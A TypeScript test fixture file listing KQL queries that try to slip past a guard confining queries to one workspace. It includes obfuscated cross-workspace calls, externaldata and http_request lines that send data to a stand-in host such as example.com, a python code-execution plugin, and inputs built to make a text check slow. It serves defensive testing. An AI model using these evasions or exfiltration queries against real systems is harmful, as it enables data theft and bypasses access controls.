/**
 * Queries that reach another workspace in a spelling a reader of KQL may take for something else: the cases a review
 * found in which a reader of tokens saw no call where the service runs one. The unit tests hold the guard against
 * each of them, the integration test the whole server.
 */
export const spellingsReadDifferently = (other: string): [string, string][] => [
    ['a comment ended by a lone carriage return', `T // x\r| union workspace("${other}").T`],
    ['a comment ended by a line separator', `T // x\u2028| union workspace("${other}").T`],
    ['a comment ended by a paragraph separator', `T // x\u2029| union workspace("${other}").T`],
    ['a comment ended by a next-line character', `T // x\u0085| union workspace("${other}").T`],
    ['a verbatim string as a bracketed name', `union [@'workspace']("${other}").T`],
    ['an obfuscated string as a bracketed name', `union [h'workspace']("${other}").T`],
    ['an obfuscated verbatim string as a bracketed name', `union [h@"workspace"]("${other}").T`],
    ['a multi-line string as a bracketed name', `union [\`\`\`workspace\`\`\`]("${other}").T`],
    ['joined strings as a bracketed name', `union ['work' 'space']("${other}").T`],
    ['an escape in a bracketed name', `union ['work\\x73pace']("${other}").T`],
    ['a name in braces', `union {workspace}("${other}").T`],
    ['a datetime literal read raw', `print x=datetime("), y=toscalar(workspace("${other}").T | count) //")`],
    ['a timespan literal read raw', `print x=time("), y=toscalar(workspace("${other}").T | count) //")`],
    ['a guid literal read raw', `print x=guid("), y=toscalar(workspace("${other}").T | count) //")`],
    ['a long literal read raw', `print x=long('), y=toscalar(workspace("${other}").T | count) //')`],
    [
        'a long literal with a multi-line quote',
        `print x=long(\`\`\`), y=toscalar(workspace("${other}").T | count) //\`\`\``,
    ],
    ['an int literal with a comment sign', `print x=int(//), y=toscalar(workspace("${other}").T | count)`],
    ['a zero width space before the parenthesis', `union workspace\u200b("${other}").T`],
    ['a Mongolian vowel separator before the parenthesis', `union workspace\u180e("${other}").T`],
    ['a no-break space before the parenthesis', `union workspace\u00a0("${other}").T`],
    ['a byte order mark before the parenthesis', `union workspace\ufeff("${other}").T`],
    ['=~ before a ~~~ string', `T | where a =~~~~ \`\`\` ~~~ or true | union (workspace("${other}").T) // \`\`\``],
    ['!~ before a ~~~ string', `T | where a !~~~~ \`\`\` ~~~ or true | union (workspace("${other}").T) // \`\`\``],
    ['in~ before a ~~~ string', `T | where a in~~~~ \`\`\` ~~~ | union (workspace("${other}").T) // \`\`\``],
    ['a directive line with a multi-line quote', `# \`\`\`\nunion workspace("${other}").T // \`\`\``],
    ['a directive line with a quote', `#x "\nunion workspace("${other}").T`],
    ['a directive that connects elsewhere', `#connect cluster("${other}").database("d")\nT`],
];

/**
 * Queries that read from outside the workspace, or send something out, without calling one of the seven functions
 * that name another place: the constructs the reviews found. Every layer of the guard rejects each of them.
 */
export const waysOutWithoutSuchACall = (other: string): [string, string][] => [
    ['externaldata with a verbatim address', 'externaldata(a:string)[@"https://example.com/x.csv"] with(format="csv")'],
    [
        'externaldata that carries data out in its address',
        'externaldata(a:string)["https://example.com/x.csv?d=secret"]',
    ],
    ['externaldata inside an in list', 'T | where a in ((externaldata(a:string)[h@"https://example.com/x"]))'],
    [
        'externaldata with an address from a query parameter',
        'declare query_parameters(U:string="https://example.com"); externaldata(a:string)[U]',
    ],
    ['externaldata in its other spelling', 'external_data(a:string)["https://example.com/x.csv"]'],
    ['externaldata after a comment', 'externaldata // (\n(a:string)["https://example.com/x.csv"]'],
    [
        'an inline external table',
        'inline_external_table (a:string) kind=storage dataformat=csv (h@"https://example.com/x")',
    ],
    ['an external table', 'external_table("x")'],
    ['an external table by a quoted name', "['external_table']('x')"],
    ['a stored query result', 'stored_query_result("x")'],
    ['a stored graph', 'graph("g")'],
    ['an entity group by its name', 'entity_group("x")'],
    ['an entity group written out', `let g = entity_group [cluster("${other}").database("d")]; T`],
    ['macro-expand over a stored entity group', 'macro-expand MyStored as X (X.T)'],
    ['a plugin that runs a query elsewhere', 'evaluate execute_query("https://adx.example.com","w","T|take 1")'],
    [
        'a plugin that runs a command elsewhere',
        'evaluate execute_show_command("https://adx.example.com","w",".show tables")',
    ],
    ['a plugin that sends a request', 'evaluate http_request("https://example.com/?d=1")'],
    ['a plugin that posts a request', 'evaluate http_request_post("https://example.com/")'],
    ['a plugin that asks an SQL server', 'evaluate sql_request("Server=x","select 1")'],
    ['a plugin that asks Cosmos DB', 'evaluate cosmosdb_sql_request("AccountEndpoint=x","d","c","SELECT 1")'],
    ['a plugin that reads an external table', 'evaluate external_datatable("x")'],
    [
        'a plugin that reads storage for its schema',
        'evaluate infer_storage_schema(dynamic({"StorageContainers":["https://example.com/c;x"],"DataFormat":"csv"}))',
    ],
    ['a plugin that sends text to a model', 'T | evaluate ai_embed_text(a,"https://example.com")'],
    ['a plugin that runs code', 'T | evaluate python(typeof(*), "result = df")'],
    ['a plugin nobody reviewed', 'T | evaluate some_new_plugin(a)'],
    ['a plugin after a comment', 'T | evaluate // bag_unpack(a)\n http_request("https://example.com/")'],
    ['a plugin on the line after evaluate', 'T | evaluate\nhttp_request("https://example.com/")'],
    ['a plugin by a quoted name', "T | evaluate ['http_request']('https://example.com/')"],
    ['a plugin with a sign in front of its name', 'T | evaluate $bag_unpack(d)'],
    ['a plugin with a sign in front of its name, on the next line', 'T | evaluate \n$bag_unpack(d)'],
    ['a plugin with a sign inside its name', 'T | evaluate bag_unpack$http_request(d)'],
    ['a plugin behind a hint', 'T | evaluate hint.distribution=per_node http_request("https://example.com/")'],
    [
        'an internal function that calls any function by its name',
        `print __invoke("workspace", typeof(string), "${other}")`,
    ],
    ['another internal function', 'print __cast(1, typeof(string))'],
    ['an internal function by a quoted name', `['__invoke']("workspace", typeof(string), "${other}")`],
    ['a quoted name that starts like an internal function', `union ['__workspa~~~ce']("${other}").T`],
    ['a quoted name that starts like an internal function, after a blank', `union [' __wo rk'] ("${other}").T`],
    ['a letter outside ASCII in a quoted function name', `['work\u017fpace']("${other}").T`],
    ['workspace with an index in brackets', `workspace["${other}"].T`],
    ['workspace with an index in brackets and single quotes', `workspace['${other}']`],
    ['workspace with a comment before the bracket', `workspace // x\n["${other}"].T`],
    ['workspace as the value of a let', `let w=workspace; w("${other}").T`],
    ['workspace in parentheses as the value of a let', `let w = (workspace); w("${other}").T`],
    ['workspace on its own line as the value of a let', `let w =\n    workspace;\nw("${other}").T`],
    ['workspace after a comment as the value of a let', `let w = // the function\nworkspace;\nw("${other}").T`],
    ['cluster as the value of a let', `let c = cluster; c("${other}").database("d").T`],
    ['a plugin called behind invoke', 'T | invoke http_request("https://example.com/")'],
    ['a plugin called as a function', 'execute_query("https://adx.example.com", "d", "T")'],
    ['a plugin called in a union', 'union execute_query("https://adx.example.com", "d", "T")'],
    ['a plugin called as the value of a let', 'let x = execute_query("https://adx.example.com", "d", "T"); x'],
    ['a plugin called in a print', 'print http_request("https://example.com/")'],
    ['a plugin that runs code, called behind invoke', 'T | invoke python(typeof(*), "result = df")'],
    ['a plugin called as the value of a column', 'T | extend x = ai_embed_text(a, "https://example.com")'],
    ['a plugin called by a quoted name', "T | invoke ['http_request']('https://example.com/')"],
    ['a plugin called by a quoted name, after a blank', "print ['python'] ('a')"],
    ['data that comes from outside the query', 'contextual_data_table("x")'],
    ['alias for another database', `alias database d = cluster("${other}").database("d"); T`],
    ['alias after a comment', `alias // of another place\ndatabase d = cluster("${other}").database("d"); T`],
    [
        'a pattern, which leaves a name to the sender',
        'declare pattern p = (a: string)[b: string] { ("a").["b"] = { T }; }; p("a").["b"]',
    ],
    ['workspace as the body of a view', `let w = view () { workspace }; w("${other}").T`],
    ['workspace as the body of a function', `let w = () {workspace}; w()("${other}").T`],
    ['workspace with a name in brackets behind a dot', `workspace.["${other}"].T`],
    ['workspace in parentheses with an index', `(workspace)["${other}"].T`],
    ['workspace in two parentheses with an index', `((workspace)) ["${other}"]`],
    ['workspace by a quoted name with a name in brackets behind a dot', `["workspace"].["${other}"]`],
    ['workspace by a quoted name with an index', `['workspace']["${other}"].T`],
    ['a table by a name that is an expression', `table("workspace('${other}').T")`],
    ['a table by a name with an escape', `table("workspace\\u0028'${other}').T")`],
    ['a table by a name that is computed', `table(strcat("work", "space('${other}').T"))`],
    ['a view by a name that is an expression', `materialized_view("cluster('${other}').database('d').V")`],
];

/**
 * Ways out that the parser layer rejects and the text layer does not see: in plain text they look like queries
 * people write (`docs/CONCEPT.md`, §7.3, lists them). The guard rejects each; the text layer alone would not.
 */
export const waysOutOnlyTheParserSees = (other: string): [string, string][] => [
    ['workspace as an argument in the value of a let', `let w = iff(true, workspace, app); w("${other}").T`],
    ['workspace materialized as the value of a let', `let w = materialize(workspace); w("${other}").T`],
    ['workspace as an argument of a call of a function', `let f = (w: string) { w }; f(workspace)`],
    ['workspace as a member with an index, outside a pipe', `x.workspace["${other}"].T`],
    ['workspace as the table a query starts with', 'workspace | take 1'],
    [
        'a table by a name that is handed in, with a blank before the parenthesis',
        'let f = (name: string) { table (name) }; f("T")',
    ],
    ['a word with two underscores in front, called or not', 'T | where __x == 1'],
];

/**
 * What looks like the queries above and stays allowed: a function that is saved in the workspace. The guard does
 * not see into it; whoever confines a source reviews the functions saved in its workspace.
 */
export const savedFunctionQueries = ['SavedFunction()', 'SavedFunction', 'SavedFunction("a") | take 1'];

/**
 * Texts that are made to be read again and again by a check which starts anew at every word: long, valid and
 * harmless, with many places from which the same lines follow. Each is about `chars` characters long. A check
 * that passes over its text once takes twice as long for twice the text; one that starts anew, four times.
 *
 * The text layer does not know what a comment or a string is, so most of each text stands in one: that way the
 * parser has little to do with it.
 */
export const textsReadAgainAndAgain = (chars: number): [string, string][] => {
    const times = (text: string, share: number): string => text.repeat(Math.round((chars * share) / text.length));
    const inAString = (text: string): string => `print \`\`\`\n${text}\`\`\``;
    return [
        ['evaluate before lines of comments', `${times('//pivot evaluate//\n', 0.52)}${times('//\n', 0.48)}pivot`],
        [
            'alias and declare before lines of comments',
            `${times('//T alias//declare//\n', 0.52)}${times('//\n', 0.48)}T`,
        ],
        ['names before comments on one line', `T // ${times('app//', 1)}`],
        ['names on lines of their own behind comments', inAString(times('x // c\n(app)\n', 1))],
        ['brackets behind near names and before parentheses', inAString(times(`['${'a'.repeat(190)} ]\n(x)\n`, 1))],
        ['table and names before blanks', `T // ${times(`table${' '.repeat(40)}workspace${' '.repeat(40)}`, 1)}`],
    ];
};
